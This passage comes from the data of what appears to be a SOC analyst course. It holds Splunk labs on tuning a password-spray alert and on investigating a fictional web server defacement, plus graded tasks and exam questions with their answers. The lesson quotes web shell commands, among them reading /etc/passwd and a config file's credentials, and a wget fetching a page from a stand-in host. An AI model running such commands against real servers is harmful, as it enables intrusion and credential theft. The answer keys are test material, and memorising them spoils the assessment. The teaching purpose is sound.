<p>Wednesday's logs (2027-01-27 00:00 to 18:00 UTC) are in <code>index=kestrel</code> with Monday's sourcetypes: <code>kestrel:winauth</code>, <code>kestrel:dns</code>, <code>kestrel:proxy</code> and <code>kestrel:fw</code>. The firewall log now also includes the internal segmentation firewall (<code>src_zone=users</code> or <code>servers</code>, <code>dest_zone=servers</code>). Because Monday's data shares the index and sourcetypes, every ticket search carries <code>earliest=</code> and <code>latest=</code> in the SPL, which override the time picker: keep them when you edit, and change them to widen the window. Ticket times are Central (CST, UTC-6); the logs are UTC.</p>`,
        steps: [
          { text: 'Tasks 1 and 2: open Kestrel Search from this lab (time picker on Monday 2027-01-25), run the spray alert search (EventCode=4625, bin _time span=10m, stats count BY _time, IpAddress, where count>=10) and count its rows. Apply the alert settings below (every 10 minutes, throttle on IpAddress for 60 minutes) to those rows to count notifications. Save it as KST - Auth - Password spray from single source.', min: 8 },
          { text: 'Open the SOC Console, choose the SIEM alert queue (Wednesday), and scan all ten tickets before opening one. Use the rule table below to note which rule fired each ticket: four rules fired twice, with different outcomes.', min: 3 },
          { text: 'Work KST-3101 to KST-3103. Open each alert search, read what it saw, then refine it: for 3101 drop the host filter and add the logoffs (4634), for 3102 widen to the whole night and look up the source, for 3103 group the host\'s queries by record_type and reply_code. Submit each triage with a note that quotes your deciding search.', min: 17 },
          { text: 'Work KST-3104 to KST-3106. Two of these tickets share a source IP: before you decide either, search that IP across every sourcetype (src_ip=... OR IpAddress=...) for the whole day and look it up in kestrel_assets. For 3104, follow the host from kestrel:dns into kestrel:proxy.', min: 18 },
          { text: 'Work KST-3107 and KST-3108. For 3107, list every event for the account oldest first, including the ones before the alert window, and read the Status and SubStatus values. For 3108, count users, HTTP methods and status codes for the domain over the whole day.', min: 11 },
          { text: 'Work KST-3109 and KST-3110. For 3109, compare the eight rows with each other (user agent, URL, which hosts). For 3110, widen the window to the rest of the day and group by user, http_method and status.', min: 12 },
          { text: 'Save the refined searches that decided three of your tickets with Save As > Report (title KST - Triage - <ticket and question>), and write one tuning change for each ticket you closed as false positive or benign true positive. You need both for the Submit step.', min: 3 }
        ],
        console: 'w3-queue',
        search: { datasets: ['w03-kestrel-winauth-2027-01-25', 'w03-kestrel-assets'], query: 'index=kestrel sourcetype=kestrel:winauth EventCode=4625 | stats count BY IpAddress | sort - count', earliest: '01/25/2027:00:00:00', latest: '01/26/2027:00:00:00' },
        files: [
          { name: 'kestrel-winauth-2027-01-27.csv', path: 'data/labs/w03/kestrel-winauth-2027-01-27.csv', note: 'Wednesday Windows Security events from DCs and servers, 00:00 to 18:00 UTC (532 rows). Sourcetype kestrel:winauth.' },
          { name: 'kestrel-dns-2027-01-27.csv', path: 'data/labs/w03/kestrel-dns-2027-01-27.csv', note: 'Wednesday DNS query log (2,059 rows). Sourcetype kestrel:dns.' },
          { name: 'kestrel-proxy-2027-01-27.csv', path: 'data/labs/w03/kestrel-proxy-2027-01-27.csv', note: 'Wednesday web proxy log (980 rows). Sourcetype kestrel:proxy.' },
          { name: 'kestrel-fw-2027-01-27.csv', path: 'data/labs/w03/kestrel-fw-2027-01-27.csv', note: 'Wednesday perimeter and internal segmentation firewall log (1,473 rows). Sourcetype kestrel:fw.' },
          { name: 'kestrel_assets.csv', path: 'data/labs/w03/kestrel_assets.csv', note: 'Asset lookup from Tuesday; it covers Wednesday\'s hosts too.' }
        ],
        data: `<p><strong>Spray alert settings (tasks 1 and 2).</strong> Name <code>KST - Auth - Password spray from single source</code>. Schedule cron <code>*/10 * * * *</code>, time range <code>earliest=-10m@m latest=@m</code>, trigger for each result, throttle on <code>IpAddress</code> for 60 minutes.</p>
<p><strong>The six rules that filled Wednesday's queue</strong></p>
<table>
<tr><th>Rule (alert name)</th><th>Schedule and throttle</th><th>Logic</th></tr>
<tr><td>KST - Auth - Privileged logon to domain controller outside business hours</td><td>Every 15 minutes; throttle 4 hours per account</td><td>EventCode=4624 LogonType=10, TargetUserName=adm_*, ComputerName=KST-DC-*, between 23:00 and 13:00 UTC</td></tr>
<tr><td>KST - Network - Internal host connecting to many server ports</td><td>Every 10 minutes; throttle 2 hours per src_ip</td><td>kestrel:fw dest_zone=servers, 50 or more distinct dest_ip:dest_port pairs per src_ip in 10 minutes</td></tr>
<tr><td>KST - DNS - Query volume above 400 per hour from one host</td><td>Hourly, previous hour</td><td>kestrel:dns count per src_ip &gt; 400</td></tr>
<tr><td>KST - Auth - Brute force against single account</td><td>Every 10 minutes; throttle 60 minutes per account</td><td>EventCode=4625, 20 or more per TargetUserName and IpAddress in a 10-minute bin</td></tr>
<tr><td>KST - Proxy - First request to a newly registered domain</td><td>Every 5 minutes</td><td>category=newly-registered-domain, first request to that dest_host in 30 days</td></tr>
<tr><td>KST - Proxy - Possible C2 beaconing (regular interval)</td><td>Hourly over the last 4 hours; trigger once, throttle 24 hours</td><td>streamstats gap per src_ip and dest_host; count &gt;= 20 AND stdev(gap) &lt; 30 seconds</td></tr>
</table>
<p>Kestrel Search tips: a ticket button only preloads the search; nothing is graded in Kestrel Search itself. If a refined search returns nothing, check that your <code>earliest</code>/<code>latest</code> still cover the window you mean (UTC), and that field names keep their case (<code>IpAddress</code> in kestrel:winauth, <code>src_ip</code> in the others).</p>`,
        tasks: [
          { q: 'How many rows does the spray alert search return over the whole day (10-minute bins, count>=10 per IpAddress)?', accept: ['2', 'two'], hint: 'EventCode=4625 | bin _time span=10m | stats count BY _time, IpAddress | where count>=10', explain: 'Two rows, both for 10.40.12.33: the 08:40 bin with 39 failures and the 09:10 bin with 38. tnguyen\'s 5 failures before the lockout stay under the threshold, as do normal typos.' },
          { q: 'With the alert running every 10 minutes and throttled on IpAddress for 60 minutes, how many notifications would Monday have produced?', accept: ['1', 'one'], hint: 'The first row notifies and starts a 60-minute suppression for that IP. Is the second row inside it?', explain: 'One. The 08:50 run notifies for 10.40.12.33 (08:40 bin) and suppresses that IP until 09:50. The 09:20 run finds the 09:10 row but it is suppressed. One attack, one ticket. Note the cost: the kpatel success at 09:16 is not visible in this alert, so the separate "spray with success" detection matters.' }
        ]
      },
      check: { questions: [
        { q: 'An analyst needs session duration per user from VPN logs, and every event has a session_id field. Which approach is BEST?', options: ['transaction session_id maxevents=10000 | table session_id, duration', 'join session_id [search index=vpn action=logoff]', 'stats range(_time) AS duration, count BY session_id', 'dedup session_id | table session_id, _time'], answer: 2, explain: 'When events share an identifier, stats with range(_time) produces duration and count in parallel on the indexers. transaction works but is slower and memory-bound; join and dedup do not compute durations.' },
        { q: 'Which search identifies Windows servers that have stopped sending logs, most efficiently?', options: ['| tstats latest(_time) AS last where index=* by host | where last < relative_time(now(), "-2h")', 'index=* earliest=-30d | stats latest(_time) AS last BY host | where last < relative_time(now(), "-2h")', 'index=* earliest=-2h | dedup host | table host, _time', '| inputlookup kestrel_assets | table host, criticality'], answer: 0, explain: 'tstats reads only index files, so it checks every host quickly, and the where clause flags hosts silent for over two hours. The index=* stats version finds the same hosts but reads 30 days of raw events to do it; dedup host over the last two hours shows who is sending, not who stopped; the asset list says nothing about logging.' },
        { q: 'A spray alert runs every 10 minutes and creates a ticket for every row. During a 2-hour attack from one IP the SOC receives 12 tickets. What setting BEST fixes this without hiding attacks from other IPs?', options: ['Change the alert to real-time so it fires only once per attack', 'Trigger once per day instead of for each result', 'Raise the threshold to 500 failures per window', 'Throttle per IpAddress for a suitable period, such as 60 minutes'], answer: 3, explain: 'Throttling by the entity field suppresses repeats for that IP only, so a second attacker still alerts. A higher threshold or a daily trigger would hide real attacks.' },
        { q: 'An alert runs every 15 minutes with a time range of the last 60 minutes and no throttling. What problem will this cause?', options: ['Gaps appear between windows, so some events are never searched', 'Each event is evaluated in four runs, creating duplicate alerts', 'The scheduler skips the alert because its window is too long', 'Splunk forces the alert to use tstats to read the longer window'], answer: 1, explain: 'Overlapping windows evaluate each event in four consecutive runs. Match the window to the schedule (or throttle) to avoid duplicates.' },
        { q: 'Logs from the firewall reach Splunk about 4 minutes after the events happen. An alert runs every 10 minutes over earliest=-10m@m latest=@m. What is the risk, and the fix?', options: ['No risk; the scheduler holds each run until the forwarders report that late data has arrived', 'The search will fail on incomplete buckets; switch the alert to real-time', 'Duplicate alerts, because late events are counted twice; add throttling', 'Late events are missed; shift the window back, for example earliest=-15m@m latest=-5m@m'], answer: 3, explain: 'The window is based on event time. Events that arrive after the run are never searched by that run or the next. Shifting the window back gives late data time to arrive.' },
        { q: 'Which statement about tstats is correct?', options: ['It can search any search-time extracted field, just faster than a normal search', 'It is slower than a normal search but more accurate, because it reads every raw event on disk', 'It reads index files and accelerated summaries, so it sees only indexed and data model fields', 'It works only inside Enterprise Security correlation searches, not in Search'], answer: 2, explain: 'tstats is fast because it reads tsidx files rather than raw events, which limits it to indexed fields and accelerated data model fields.' },
        { q: 'A dashboard has four panels that each search the same day of proxy logs with different stats commands. Page loads are slow and the search head is busy. What is the BEST improvement?', options: ['Use one base search and let the panels post-process it as chain searches', 'Convert every panel to a real-time search so results stream in as events arrive', 'Add more panels so each search returns a smaller share of the results', 'Remove the time picker so every panel searches a fixed default range'], answer: 0, explain: 'A base search retrieves the events once and each panel post-processes the shared result, cutting four searches to one. Real-time panels would make the load worse.' },
        { q: 'In a dashboard search, what does src_ip=$src_tok$ do?', options: ['Searches for the literal text $src_tok$, because dollar signs have no special meaning in SPL', 'Inserts the value of a dashboard input token, so the panel reruns when the input changes', 'Calls a search macro named src_tok and pastes its SPL into the search', 'Reads src_ip from a lookup table named src_tok before the search runs'], answer: 1, explain: 'Inputs set tokens, and searches refer to tokens with dollar signs. Changing the input reruns every panel that uses the token.' },
        { q: 'A detection engineer wants every SOC search to reference the authentication index in a way that can be changed in one place. What should they use?', options: ['A lookup', 'A data model', 'A search macro', 'A dashboard token'], answer: 2, explain: 'A macro holds reusable SPL such as index=... sourcetype=... and is called with backticks. Changing the macro updates every search that uses it.' },
        { q: 'The SOC gets 300 low-confidence alerts a day from many small detections, and analysts ignore most of them. Which approach BEST addresses this?', options: ['Disable every low-severity detection so analysts can spend their time on the high-severity queue', 'Run all detections in real-time so each alert is fresher when it is reviewed', 'Email every alert to the CISO so leadership sees the volume problem', 'Risk-based alerting: detections add risk to a user or host, and only the total alerts'], answer: 3, explain: 'Risk-based alerting keeps the weak signals but only creates an alert when several add up on the same entity, reducing fatigue without losing coverage.' }
      ] },
      submit: {
        prompt: 'Write two things for Marcus Chen. First, the production specification for the password-spray alert you replayed today: name, SPL, schedule and time range (with reasoning about late data), trigger, throttle (and what it hides), severity, and a five-step Tier 1 runbook. Second, a tuning note for one Wednesday ticket that you closed as a benign true positive or a false positive: the refined SPL that proved it, the exact change you would make to the rule, and the real attack from the same queue that the rule must still catch after your change.',
        minWords: 200,
        rubric: ['Complete spray alert spec with SPL, schedule, window, trigger and throttle', 'Throttle choice explained, including what it could hide', 'A practical five-step Tier 1 runbook', 'A narrow, documented tuning change backed by a refined SPL search from the queue', 'Shows the tuned rule would still catch the related true positive']
      }
    },
    {
      n: 4,
      title: 'Scenario "Defaced"',
      summary: 'Independent investigation of a defacement of KST-WEB-01 from Kestrel web, CMS and firewall logs, with the SPL that proves each answer. Week exam and portfolio.',
      learn: { html: `
<p>Thursday 2027-01-28, 07:52 Central (13:52 UTC). Kestrel's marketing manager calls the SOC: the home page of www.kestrelmfg.example shows a black page with a slogan instead of pump assemblies. IT ops (Jordan Smith) restores the page from backup at about 14:06 UTC and asks the SOC the questions every defacement raises: <strong>how did they get in, what else did they touch, and are they still in?</strong> Today you answer those questions from the logs alone. This lesson is the method; the lab is the case.</p>

<h4>The shape of a web compromise</h4>
<p>Most web defacements and web-server compromises follow the same stages. Each stage leaves a different trace, often in a different log.</p>
<table>
<tr><th>Stage</th><th>What the attacker does</th><th>Where it shows</th><th>ATT&amp;CK</th></tr>
<tr><td>Reconnaissance</td><td>Runs a scanner or word list to find admin pages, backups, old files</td><td>Web access log: hundreds of 404s from one client, tool user agent</td><td>T1595.003 Active Scanning: Wordlist Scanning</td></tr>
<tr><td>Initial access</td><td>Guesses the admin password, or exploits a vulnerability</td><td>Web log: many POSTs to the login page; application audit log: failed logins with usernames</td><td>T1110.001 Brute Force: Password Guessing; T1078 Valid Accounts once it works</td></tr>
<tr><td>Persistence</td><td>Uploads a web shell: a script on the server that runs commands sent in requests</td><td>Application audit log: file upload; web log: requests to a new .php file under uploads/</td><td>T1505.003 Server Software Component: Web Shell</td></tr>
<tr><td>Discovery</td><td>Runs id, whoami, uname, reads config files for database passwords</td><td>Web log: the commands appear in the URL query string</td><td>T1033 System Owner/User Discovery; T1082 System Information Discovery</td></tr>
<tr><td>Tool or content transfer</td><td>Downloads files from the internet onto the server</td><td>Firewall: the web server opening an outbound connection</td><td>T1105 Ingress Tool Transfer</td></tr>
<tr><td>Impact</td><td>Replaces the home page</td><td>Web log: the size of the home page changes</td><td>T1491.002 Defacement: External Defacement</td></tr>
</table>
<p>The defacement is the loud, final stage. The dangerous part for Kestrel is everything before it: a web shell gives the attacker a command line on a DMZ server, and anything readable by the web server account (configuration files, database credentials) should be considered exposed.</p>

<h4>The three Kestrel sources for this case</h4>
<table>
<tr><th>Source</th><th>Sourcetype in the lab</th><th>Key fields</th><th>What it can prove</th></tr>
<tr><td>nginx access log on KST-WEB-01</td><td><code>access_combined</code></td><td>clientip, method, uri, uri_path, status, bytes, useragent</td><td>Who requested what, and what the server answered. Not the POST body.</td></tr>
<tr><td>SiteForge CMS audit log (the PHP content management system behind the site), JSON</td><td><code>kestrel:cms</code></td><td>event, user, src_ip, reason, file, path</td><td>Which accounts logged in or failed, which files were uploaded or deleted.</td></tr>
<tr><td>DMZ firewall traffic log</td><td><code>kestrel:fw</code></td><td>src_ip, dest_ip, dest_port, action, rule</td><td>Connections in and out of the DMZ, including any the web server started.</td></tr>
</table>
<p>None of these sources shows everything. The access log sees the login attempts but not the usernames; the CMS log sees the usernames but not the commands run through the web shell; the firewall sees the server reaching out but not why. Correlating them on time and IP is the investigation.</p>

<h4>Method: work the timeline forward and backward</h4>
<ol>
<li><strong>Anchor on the known fact.</strong> The page changed. Find when: <code>uri_path="/" | stats count, min(_time), max(_time) BY bytes</code>. A different byte count for the same page means different content.</li>
<li><strong>Look just before the anchor.</strong> What requests reached the server in the hour before the change, from which clients? Unusual paths (a .php file under uploads/) and unusual user agents (curl, python-requests) stand out.</li>
<li><strong>Follow the client.</strong> Take the suspicious IP and list everything it did, oldest first: <code>clientip=X | sort 0 _time | table _time, method, uri, status, bytes, useragent</code>.</li>
<li><strong>Explain how it got access.</strong> Where did that IP first appear? What did the CMS log record for it?</li>
<li><strong>Look for a second actor.</strong> Attackers often scan from one address and attack from another. Search for the reconnaissance pattern (404 bursts, scanner user agents) earlier in the day.</li>
<li><strong>Check the network.</strong> Did the web server connect out to anything it normally does not?</li>
<li><strong>Write the timeline</strong>, with the search that proves each line.</li>
</ol>

<h4>Reading web shell activity</h4>
<p>A simple PHP web shell takes a command from a URL parameter, runs it, and returns the output. In the access log it looks like this (illustrative, not from your data):</p>
<pre class="data">192.0.2.99 - - [12/Mar/2027:02:14:09 +0000] "GET /images/logo-old.php?cmd=cat%20%2Fetc%2Fhosts HTTP/1.1" 200 312 "-" "curl/8.5.0"</pre>
<p>Signs: a script file in a folder meant for images or uploads; a parameter whose values are shell commands; tool user agents rather than browsers; small, varying response sizes (command output). The command is URL-encoded: <code>%20</code> is a space and <code>%2F</code> is a slash. Splunk decodes it for you:</p>
<pre>index=kestrel sourcetype=access_combined uri_path="/images/logo-old.php"
| rex field=uri "\\?cmd=(?&lt;cmd&gt;[^&amp;]+)"
| eval cmd=urldecode(cmd)
| sort 0 _time
| table _time, clientip, cmd, status, bytes</pre>
<p>The <code>rex</code> captures everything after <code>?cmd=</code> up to the next <code>&amp;</code>, and <code>urldecode()</code> turns it back into the text the attacker typed. Note <code>sort 0 _time</code>: Splunk returns newest events first, and a command history must be read oldest first.</p>
<p>Web shells can also take commands in POST bodies or cookies, which the access log does not record. If you see a suspicious script receiving POSTs with no visible parameters, the server itself (file system, process logs, EDR) is the next evidence source.</p>

<h4>Proving the brute force</h4>
<p>From the access log alone you can show volume and outcome. Many login pages answer a failed attempt with a 200 (the form again, with an error) and a success with a 302 redirect to the dashboard:</p>
<pre>index=kestrel sourcetype=access_combined method=POST uri_path="/admin/login.php"
| stats count BY clientip, status</pre>
<p>Then the application log gives you the accounts:</p>
<pre>index=kestrel sourcetype=kestrel:cms event IN (login_failed, login_success)
| stats count BY src_ip, user, event, reason</pre>
<p>Notice the order an attacker tries usernames. Trying a name that does not exist (reason <code>unknown_user</code>) and then switching to one that does tells you the application leaks whether a username is valid, which is a finding for the web team in itself.</p>

<h4>Scoping and response</h4>
<p>For a web shell on a DMZ server, Kestrel's runbook treats the server as compromised, not just the page: P2 at minimum, escalated to Tier 2. Containment options are to isolate the server or put up a maintenance page, preserve the disk and logs before rebuilding, disable the compromised CMS account, and rotate every credential the web server could read (the database password in the config file the attacker viewed). Restoring index.html from backup removes the symptom but not the web shell or the access. Restoration is the last step, not the first.</p>
<p>The firewall rule that let the web server reach the internet on port 80 is also a finding. Servers in a DMZ rarely need general outbound web access; limiting egress to known update servers would have stopped the download of the defacement page.</p>

<h4>Building your saved-search portfolio</h4>
<p>This week's deliverable is 15 saved SPL searches with write-ups. "Saved" means saved in Kestrel Search: run the search, click <strong>Save As > Report</strong>, and give it the portfolio name. The Reports page (Reports in the app bar) keeps all of them with your progress, reruns any of them with one click, and is where your instructor checks that each one runs as written. At work the same habit is Splunk's Save As &gt; Report, shared in the team app. The write-up for each saved search is short and complete:</p>
<pre class="data">Name:      KST - Web - Web shell command history
Question:  What commands were run through a suspected web shell, in order?
SPL:       index=kestrel sourcetype=access_combined uri_path="&lt;shell path&gt;" | rex ... | eval cmd=urldecode(cmd) | sort 0 _time | table ...
Result:    (what it returned on the Kestrel data, one or two lines)
Adapt it:  change uri_path and the parameter name in the rex; works for any GET-based shell</pre>
<p>Write the entry so an analyst who has never seen this case could reuse the search on a different server next month.</p>

<div class="callout"><strong>Exam tip:</strong> For web attacks, CySA+ scenarios often give a handful of access log lines and ask what is happening. Read the status codes and user agents first: a burst of 404s is discovery, a run of POSTs to a login page followed by a 302 is a successful brute force, and a GET with a shell command in the query string is a web shell or command injection.</div>
<div class="callout"><strong>Analyst tip:</strong> State the time zone in every timeline line. "03:41:07 UTC (21:41:07 Central, the evening before)" prevents a manager from reading your report and asking why nobody noticed at 3:41 in the morning.</div>
` },
      lab: {
        title: 'Scenario "Defaced": investigate KST-WEB-01',
        intro: `<p>Work this one alone. The three files for Thursday 2027-01-28 are indexed in Kestrel Search in <code>index=kestrel</code>: the access log as <code>access_combined</code> with host <code>KST-WEB-01</code>, the CMS audit log (one JSON object per line) as <code>kestrel:cms</code>, and the DMZ firewall CSV as <code>kestrel:fw</code>. Open Kestrel Search from this lab: the time picker is set to 2027-01-28 (UTC). Monday's web log is also in the index with the same sourcetype, so the time range matters. For every answer, save the search that proves it with <strong>Save As > Report</strong>, titled <code>KST - Web - ...</code> or <code>KST - Network - ...</code>: these become part of today's portfolio.</p>
<p>Known facts: the defacement was reported at 13:52 UTC. Jordan Smith restored the home page from backup at about 14:06 UTC. The public IP of KST-WEB-01 is 203.0.113.10; its DMZ address is 172.16.10.10.</p>`,
        steps: [
          { text: 'Open Kestrel Search from this lab, check that the time range is 2027-01-28, and run | tstats count where index=kestrel by sourcetype to confirm the Thursday events are there.', min: 4 },
          { text: 'Tasks 1 and 2: find the client with the most 404s on 2027-01-28 and read its user agent.', min: 6 },
          { text: 'Task 3: count POSTs to /admin/login.php by clientip and status.', min: 5 },
          { text: 'Tasks 4 to 6: in kestrel:cms, count login_failed and login_success by user and src_ip, then find the exact time of the successful login.', min: 9 },
          { text: 'Task 7: find the file_upload event in kestrel:cms and confirm requests to that file in the access log.', min: 6 },
          { text: 'Task 8: extract the c parameter from requests to the uploaded file with rex, urldecode it, sort oldest first, and table the command history.', min: 9 },
          { text: 'Task 9: in kestrel:fw, find connections where src_ip is the web server\'s DMZ address, and compare them with the command history times.', min: 6 },
          { text: 'Task 10: count requests for / by bytes and identify the defaced version of the page.', min: 6 },
          { text: 'Write a timeline of at least eight lines, each with a UTC time, the event, the ATT&CK technique where one applies, and the name of the saved search that proves it.', min: 10 }
        ],
        tools: [{ id: 'decoder', scenario: 'scratch', label: 'Open CyberChef' }],
        search: { datasets: ['w03-kst-web01-access-2027-01-28', 'w03-kst-web01-cms-audit-2027-01-28', 'w03-kst-dmz-fw-2027-01-28', 'w03-kestrel-web-2027-01-25', 'w03-kestrel-ioc'], query: '| tstats count where index=kestrel by sourcetype', earliest: '01/28/2027:00:00:00', latest: '01/29/2027:00:00:00' },
        files: [
          { name: 'kst-web01-access-2027-01-28.log', path: 'data/labs/w03/kst-web01-access-2027-01-28.log', note: 'nginx access log, KST-WEB-01, UTC (2,354 lines). Sourcetype access_combined.' },
          { name: 'kst-web01-cms-audit-2027-01-28.json', path: 'data/labs/w03/kst-web01-cms-audit-2027-01-28.json', note: 'SiteForge CMS audit log, one JSON object per line, UTC (340 lines). Sourcetype kestrel:cms.' },
          { name: 'kst-dmz-fw-2027-01-28.csv', path: 'data/labs/w03/kst-dmz-fw-2027-01-28.csv', note: 'DMZ firewall traffic log, UTC (406 rows). Sourcetype kestrel:fw.' }
        ],
        data: `<p><strong>What the files look like</strong> (first lines):</p>
<pre class="data">kst-web01-cms-audit-2027-01-28.json
{"time":"2027-01-28T01:15:00Z","app":"siteforge","event":"cron","task":"sitemap_rebuild","user":"system"}

kst-dmz-fw-2027-01-28.csv
timestamp,src_ip,src_port,dest_ip,dest_port,transport,app,action,bytes_out,bytes_in,rule,src_zone,dest_zone
2027-01-28T00:00:20Z,172.16.10.10,53099,192.0.2.123,123,udp,ntp,allowed,90,90,dmz-ntp-out,dmz,untrust</pre>
<p><strong>Expected output shapes</strong> (placeholders, not answers):</p>
<pre class="data">CMS logins (tasks 4-6)
src_ip          user        event           reason         count
(ip)            (user)      login_failed    unknown_user   nn
(ip)            (user)      login_failed    bad_password   nnn
(ip)            (user)      login_success                  1

Command history (task 8)
_time                 clientip        cmd                 status   bytes
2027-01-28 hh:mm:ss   (ip)            (command)           200      nn

Home page versions (task 10)
bytes    count   first                 last
nnnnn    nnn     2027-01-28 hh:mm:ss   2027-01-28 hh:mm:ss
nnnn     nn      2027-01-28 hh:mm:ss   2027-01-28 hh:mm:ss</pre>
<p>Kestrel Search tips: expand an event (the arrow at the left) to see every extracted field, and click a value, then Add to search. JSON fields from the CMS log are extracted for you (<code>event</code>, <code>user</code>, <code>src_ip</code>, <code>reason</code>, <code>file</code>, <code>path</code>). <code>urldecode()</code> decodes the % codes; the URL Decode operation in CyberChef does the same if you want to check one by hand.</p>`,
        tasks: [
          { q: 'Which IP address performed the reconnaissance scan (most 404 responses on 2027-01-28)?', accept: ['198.51.100.143'], hint: 'sourcetype=access_combined status=404 | stats count BY clientip | sort - count, with the time range on 2027-01-28.', explain: '198.51.100.143 received 384 404s in under five minutes starting 03:09:52 UTC; no other client has more than 2. It is also in kestrel_ioc as a known high-volume web scanner.' },
          { q: 'Which scanning tool does its user agent name?', accept: ['nikto', 'nikto/2.1.6', 'nikto 2.1.6'], hint: 'clientip=<the scanner from task 1> | stats count BY useragent, or look at one raw event.', explain: 'The user agent is Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:nnnnnn): Nikto, an open-source web server scanner. The test number changes on every request. Among its findings: /admin/login.php returned 200, which tells the attacker where the admin login is.' },
          { q: 'Which IP address brute-forced the CMS admin login?', accept: ['198.51.100.161'], hint: 'method=POST uri_path="/admin/login.php" | stats count BY clientip, status', explain: '198.51.100.161 sent 326 POSTs to /admin/login.php from 04:02 UTC with user agent python-requests/2.31.0: 325 answered 200 (form shown again) and 1 answered 302 (redirect after success). Recon and brute force came from different addresses, a common way to avoid simple IP-based blocking.' },
          { q: 'Which CMS account did the attacker log in to?', accept: ['webadmin'], hint: 'sourcetype=kestrel:cms event=login_success | table _time, user, src_ip', explain: 'webadmin, from 198.51.100.161. The attacker first tried "admin" 40 times (reason unknown_user), then switched to webadmin. The different error reasons reveal which usernames exist.' },
          { q: 'How many failed login attempts against webadmin came before the successful login?', accept: ['285'], hint: 'sourcetype=kestrel:cms event=login_failed user=webadmin | stats count', explain: '285 login_failed events for webadmin (reason bad_password), all from 198.51.100.161, then one login_success. 40 + 285 failures + 1 success = the 326 POSTs seen in the access log, so the two sources agree.' },
          { q: 'At what time (UTC, HH:MM:SS) did the successful login happen?', accept: ['04:28:50', '4:28:50', '04:28:50 utc', '2027-01-28 04:28:50', '2027-01-28t04:28:50z', '2027-01-28 04:28:50 utc'], hint: 'The login_success event in kestrel:cms, or the 302 response to POST /admin/login.php.', explain: '04:28:50 UTC (22:28:50 Wednesday, Central). The CMS login_success and the access log 302 have the same timestamp, which ties the two sources together.' },
          { q: 'What is the file name of the uploaded web shell?', accept: ['theme-cache.php', '/uploads/2027/01/theme-cache.php', '/var/www/html/uploads/2027/01/theme-cache.php'], hint: 'sourcetype=kestrel:cms event=file_upload | table _time, user, file, path', explain: 'At 04:32:54 webadmin uploaded theme-cache.php to /var/www/html/uploads/2027/01/. A PHP file in an uploads folder, given a harmless-sounding name, is a classic web shell. The CMS should never allow executable uploads, and nginx should never execute PHP from the uploads folder.' },
          { q: 'What was the first command the attacker ran through the web shell?', accept: ['id'], hint: 'uri_path="<the uploaded file\'s web path from task 7>" | rex field=uri "\\?c=(?<cmd>[^&]+)" | eval cmd=urldecode(cmd) | sort 0 _time | table _time, cmd', explain: 'id, at 04:34:54 UTC, followed by whoami, uname -a, cat /etc/passwd, a directory listing, cat of config.php (database credentials), a wget, two cp commands that back up and then replace index.html, and rm. Ten commands in about ten minutes, all with user agent curl/8.5.0.' },
          { q: 'To which external IP did KST-WEB-01 open an outbound connection to fetch the defacement page?', accept: ['192.0.2.200', '192.0.2.200:80'], hint: 'sourcetype=kestrel:fw src_ip=172.16.10.10 | stats count BY dest_ip, dest_port, rule', explain: 'At 04:40:23 UTC, one second after the shell ran wget -q -O /tmp/k.html http://paste-drop.test/k.html, the firewall logged 172.16.10.10 to 192.0.2.200 on port 80, allowed by rule dmz-web-out-allow. Every other outbound connection from the server is NTP or the 06:15 update download. That allow rule is a finding.' },
          { q: 'How many requests for / were served the defaced version of the page?', accept: ['50', 'fifty'], hint: 'uri_path="/" | stats count, min(_time) AS first, max(_time) AS last BY bytes', explain: 'The normal home page is 24,817 bytes (261 requests). The defaced page is 1,206 bytes and was served 50 times, from 04:54:41 (the attacker checking the result) to 14:04:17 UTC, to 43 different clients. The first normal response after the restore is 14:08:04.' }
        ]
      },
      check: { title: 'Week 3 exam', questions: [
        { q: 'A correlation search reads | tstats summariesonly=true count from datamodel=Authentication where Authentication.action=failure by Authentication.src. What does it return?', options: ['Every raw failed-logon event from the Windows Security sourcetypes, newest first', 'One row per authentication product, with the number of hosts that send it logs', 'Failed logons counted per source, from accelerated summaries of every mapped product', 'Failed logons per source, read only from the raw events not yet summarized in the index'], answer: 2, explain: 'tstats from datamodel=Authentication reads the data model, and by Authentication.src gives one count per source across every product mapped to the model (Windows, VPN, Linux, cloud). summariesonly=true limits it to the accelerated summaries, which is why it is fast and why it skips, rather than reads, data that has not been summarized yet. tstats never returns raw events.' },
        { q: 'A web log shows 412 requests in four minutes from one IP, almost all returning 404, with user agent gobuster/3.6. Which ATT&CK technique BEST fits?', options: ['T1595.003 Wordlist Scanning', 'T1110.001 Password Guessing', 'T1505.003 Web Shell', 'T1491.002 External Defacement'], answer: 0, explain: 'Guessing paths from a word list to discover content is Active Scanning: Wordlist Scanning. Password guessing would target a login form.' },
        { q: 'Which SPL returns the number of different accounts each source IP failed to log on to?', options: ['EventCode=4625 | stats count BY IpAddress, TargetUserName', 'EventCode=4625 | dedup IpAddress | table IpAddress, TargetUserName', 'EventCode=4625 | top limit=20 TargetUserName', 'EventCode=4625 | stats dc(TargetUserName) BY IpAddress'], answer: 3, explain: 'dc() counts distinct values per group, giving one number per IP. count BY IpAddress, TargetUserName gives attempts per pair and leaves you to count rows, dedup keeps one event per IP, and top counts accounts across all sources.' },
        { q: 'Access log lines show GET /uploads/2027/01/img-cache.php?c=cat%20%2Fetc%2Fpasswd with status 200 and user agent curl. What is the MOST likely explanation?', options: ['A broken image link that the CMS is trying to regenerate', 'A web shell receiving operating system commands', 'A search engine crawler indexing the uploads folder', 'A password spray against the CMS login page'], answer: 1, explain: 'A PHP script in an uploads folder receiving shell commands in a parameter, from a command-line client, is a web shell. Decoded, the command is cat /etc/passwd.' },
        { q: 'Which eval function turns cat%20%2Fetc%2Fpasswd into cat /etc/passwd?', options: ['lower()', 'tostring()', 'replace()', 'urldecode()'], answer: 3, explain: 'urldecode() decodes percent-encoded characters. replace() could do it one code at a time, but urldecode is the right tool.' },
        { q: 'A login page returns 200 for failed attempts and 302 for success. The access log shows 600 POSTs from one IP: 599 with 200 and 1 with 302. What should the analyst conclude?', options: ['The attack failed, because 599 of the 600 responses were 200 OK', 'The server is misconfigured, since a login page should never return 302', 'It very likely succeeded; confirm the account in the application log', 'The 302 is a caching artifact from a proxy in front of the web server'], answer: 2, explain: 'On this application a 302 after a POST to the login page means a successful login. The application audit log confirms which account.' },
        { q: 'What is the main reason to prefer stats over transaction when events share a common field?', options: ['stats runs distributed on the indexers and avoids transaction\'s memory limits', 'transaction cannot calculate duration, so stats is needed for session length', 'stats returns the raw events grouped together, while transaction drops them', 'transaction only works on Windows event logs, not on web or proxy data'], answer: 0, explain: 'stats is distributed and memory-efficient. transaction runs on the search head, has limits such as maxevents, and is slower on large data.' },
